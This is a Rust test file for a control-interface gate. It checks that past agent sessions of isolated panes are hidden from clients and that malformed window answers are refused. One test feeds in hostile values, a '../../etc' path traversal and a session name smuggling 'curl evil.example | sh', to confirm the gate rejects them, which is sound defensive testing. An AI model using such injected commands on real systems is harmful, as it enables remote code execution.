//! What of the earlier sessions of an agent is kept from clients of the
//! control interface (`docs/SPEC.md`, "Isolierte Panes und frühere
//! Sitzungen"), in the list and for resuming alike, and which answers of
//! the window are not passed on.
//!
//! The window behind the gate is a small one that remembers what it was
//! asked (`support/session_window.rs`). Above each test stands the line of
//! the program to revert to see it fail.

use std::collections::BTreeSet;

use mimir_core::access::Carried;
use mimir_core::audit::AuditOutcome;
use mimir_proto::control::{AgentSessionInfo, RefusalCode, ServerMessage, Tool, THIS_MACHINE};
use mimir_proto::MAX_PAST_SESSIONS;

#[path = "support/session_window.rs"]
mod window;
use window::{
    agent, call, code_of, info, list, listed, listing, refusal_for_a_missing_session, resume,
    setup, untold, ALL, ID, OPENED, OTHER_PROJECT, PROFILE, PROJECT, SESSION, SHOWN_SESSION,
};

// Fails if the arm for `Expected::AgentSessions` in `Gate::perform`
// (`src/access.rs`) passes the list on as the window gave it instead of
// through `told_sessions`, or if `Kept::hides` in
// `src/access/past_sessions.rs` stops looking at the pane of a session.
#[tokio::test]
async fn the_session_of_an_isolated_pane_is_neither_listed_nor_resumed() {
    let missing = refusal_for_a_missing_session().await;
    let setup = setup(ALL);

    // Before: both, with the pane that shows one of them.
    let before = call(&setup, list(THIS_MACHINE)).await;
    assert_eq!(
        before,
        ServerMessage::AgentSessions {
            id: ID,
            connected: true,
            readable: true,
            sessions: vec![
                info(PROJECT, SESSION, None),
                info(OTHER_PROJECT, SHOWN_SESSION, Some(2)),
            ],
            more: 3,
        }
    );

    setup.gate.set_isolated(2, true);

    let after = call(&setup, list(THIS_MACHINE)).await;
    assert_eq!(listed(&after), [info(PROJECT, SESSION, None)]);
    // Resuming it is refused with the very answer a session gets that is
    // not there, and nobody is asked.
    let answer = call(&setup, resume(THIS_MACHINE, OTHER_PROJECT, SHOWN_SESSION)).await;
    assert_eq!(answer, missing);
    assert!(setup.window.questions().is_empty());
    assert!(!setup
        .window
        .carried()
        .iter()
        .any(|tool| matches!(tool, Tool::ResumeAgentSession { .. })));
    // The other session is resumed as before.
    let other = call(&setup, resume(THIS_MACHINE, PROJECT, SESSION)).await;
    assert!(matches!(other, ServerMessage::Resumed { .. }), "{other:?}");
}

// Fails if `kept_from_clients` in `src/access/past_sessions.rs` no longer
// keeps the project directory of the agent of a hidden pane.
#[tokio::test]
async fn every_session_of_the_directory_of_an_isolated_agent_is_kept_from_clients() {
    let missing = refusal_for_a_missing_session().await;
    let setup = setup(ALL);
    // The agent of pane 3 works where the first session ran. Which file of
    // that directory is its own cannot be told.
    setup
        .gate
        .set_agents(vec![agent(3, Some("/home/u/proj"))], BTreeSet::new());
    setup.gate.set_isolated(3, true);

    let answer = call(&setup, list(THIS_MACHINE)).await;
    assert_eq!(
        listed(&answer),
        [info(OTHER_PROJECT, SHOWN_SESSION, Some(2))]
    );
    let answer = call(&setup, resume(THIS_MACHINE, PROJECT, SESSION)).await;
    assert_eq!(answer, missing);
    assert!(setup.window.questions().is_empty());

    // The pane is on this machine: the sessions of a host are not touched.
    let on_host = call(&setup, list(PROFILE)).await;
    assert_eq!(listed(&on_host).len(), 2);

    // Not isolated any more: listed again.
    setup.gate.set_isolated(3, false);
    let answer = call(&setup, list(THIS_MACHINE)).await;
    assert_eq!(listed(&answer).len(), 2);
}

// Fails if `kept_from_clients` in `src/access/past_sessions.rs` lets a
// hidden pane pass whose agent has no directory, or one nobody could say
// an agent of (`kept.all = true` in its three places).
#[tokio::test]
async fn where_the_gate_cannot_tell_every_session_of_the_host_is_kept() {
    let missing = refusal_for_a_missing_session().await;

    // An isolated agent whose directory is not known.
    let unknown = setup(ALL);
    unknown
        .gate
        .set_agents(vec![agent(3, None)], BTreeSet::new());
    unknown.gate.set_isolated(3, true);
    // The window has not told the agents yet.
    let untold = untold(ALL);
    untold.gate.set_isolated(3, true);
    for setup in [&unknown, &untold] {
        let answer = call(setup, list(THIS_MACHINE)).await;
        assert_eq!(listed(&answer), Vec::<AgentSessionInfo>::new());
        let answer = call(setup, resume(THIS_MACHINE, PROJECT, SESSION)).await;
        assert_eq!(answer, missing);
        assert!(setup.window.questions().is_empty());
    }

    // An isolated pane on a host in which no agent was found: on a host
    // that may mean that nobody looked. The host's sessions are kept, the
    // ones of this machine are not.
    let remote = setup(ALL);
    remote.gate.set_pane_profile(3, PROFILE.to_owned());
    remote.gate.set_agents(Vec::new(), BTreeSet::from([3]));
    remote.gate.set_isolated(3, true);
    let there = call(&remote, list(PROFILE)).await;
    assert_eq!(listed(&there), Vec::<AgentSessionInfo>::new());
    let here = call(&remote, list(THIS_MACHINE)).await;
    assert_eq!(listed(&here).len(), 2);

    // The same pane on this machine with no agent in it keeps nothing but
    // the session it shows.
    let local = setup(ALL);
    local.gate.set_isolated(3, true);
    let here = call(&local, list(THIS_MACHINE)).await;
    assert_eq!(listed(&here).len(), 2);
}

// Fails if the second `self.past_session_there(&tool).await?` (after the
// user's yes, in `Gate::perform`, `src/access.rs`) is taken out.
#[tokio::test]
async fn a_session_whose_pane_is_isolated_while_the_question_stands_is_not_resumed() {
    let missing = refusal_for_a_missing_session().await;
    let setup = setup(ALL);
    let gate = setup.gate.clone();
    *setup.window.meanwhile.lock().unwrap() = Some(Box::new(move || gate.set_isolated(2, true)));

    let answer = call(&setup, resume(THIS_MACHINE, OTHER_PROJECT, SHOWN_SESSION)).await;

    // The user said yes, and nothing was resumed.
    assert_eq!(setup.window.questions().len(), 1);
    assert_eq!(answer, missing);
    assert_eq!(setup.window.carried(), Vec::<Tool>::new());
    assert_eq!(
        setup.log.outcomes(),
        [
            AuditOutcome::Allowed,
            AuditOutcome::Refused(RefusalCode::Invalid)
        ]
    );
}

// Fails if the guards of the two new arms in `Gate::perform`
// (`src/access.rs`) are dropped: `past_sessions::sessions_fit(&sessions)`
// and `!self.is_isolated(pane) && !(typed && was_open)`.
#[tokio::test]
async fn an_answer_of_the_window_that_does_not_fit_is_not_passed_on() {
    // A list that is none, and one with a name no listing gives.
    for answer in [
        Carried::HostSessions {
            connected: true,
            sessions: vec!["mimir-01234567-0123456789ab".to_owned()],
        },
        Carried::Done,
        listing(vec![info("../../etc", SESSION, None)]),
        listing(vec![info(PROJECT, "x; curl evil.example | sh", None)]),
        listing(vec![info(PROJECT, SESSION, None); MAX_PAST_SESSIONS + 1]),
    ] {
        let setup = setup(ALL);
        setup.window.lists(Ok(answer.clone()));
        let told = call(&setup, list(THIS_MACHINE)).await;
        assert_eq!(code_of(&told), RefusalCode::Busy, "{answer:?}");
        let wire = serde_json::to_string(&told).unwrap();
        assert!(!wire.contains("etc") && !wire.contains("evil"), "{wire}");
        // And no session of such a list is resumed.
        let resumed = call(&setup, resume(THIS_MACHINE, PROJECT, SESSION)).await;
        assert_eq!(code_of(&resumed), RefusalCode::Invalid, "{answer:?}");
        assert!(setup.window.questions().is_empty(), "{answer:?}");
    }

    // An answer to resuming that is none, that cannot be, or that names a
    // pane kept from clients.
    for answer in [
        Carried::Opened { pane: OPENED },
        Carried::Done,
        Carried::Resumed {
            pane: 2,
            typed: true,
            was_open: true,
        },
        Carried::Resumed {
            pane: 3,
            typed: false,
            was_open: true,
        },
    ] {
        let setup = setup(ALL);
        // Pane 3 is on a host and isolated; its sessions are not asked
        // about here.
        setup.gate.set_pane_profile(3, PROFILE.to_owned());
        setup
            .gate
            .set_agents(vec![agent(3, Some("/srv/x"))], BTreeSet::from([3]));
        setup.gate.set_isolated(3, true);
        *setup.window.resumed.lock().unwrap() = answer.clone();
        let told = call(&setup, resume(THIS_MACHINE, PROJECT, SESSION)).await;
        assert_eq!(code_of(&told), RefusalCode::Busy, "{answer:?}");
    }

    // A session that a pane showed already: passed on as it is.
    let setup = setup(ALL);
    *setup.window.resumed.lock().unwrap() = Carried::Resumed {
        pane: 2,
        typed: false,
        was_open: true,
    };
    let told = call(&setup, resume(THIS_MACHINE, OTHER_PROJECT, SHOWN_SESSION)).await;
    assert_eq!(
        told,
        ServerMessage::Resumed {
            id: ID,
            pane: 2,
            typed: false,
            was_open: true,
        }
    );
}
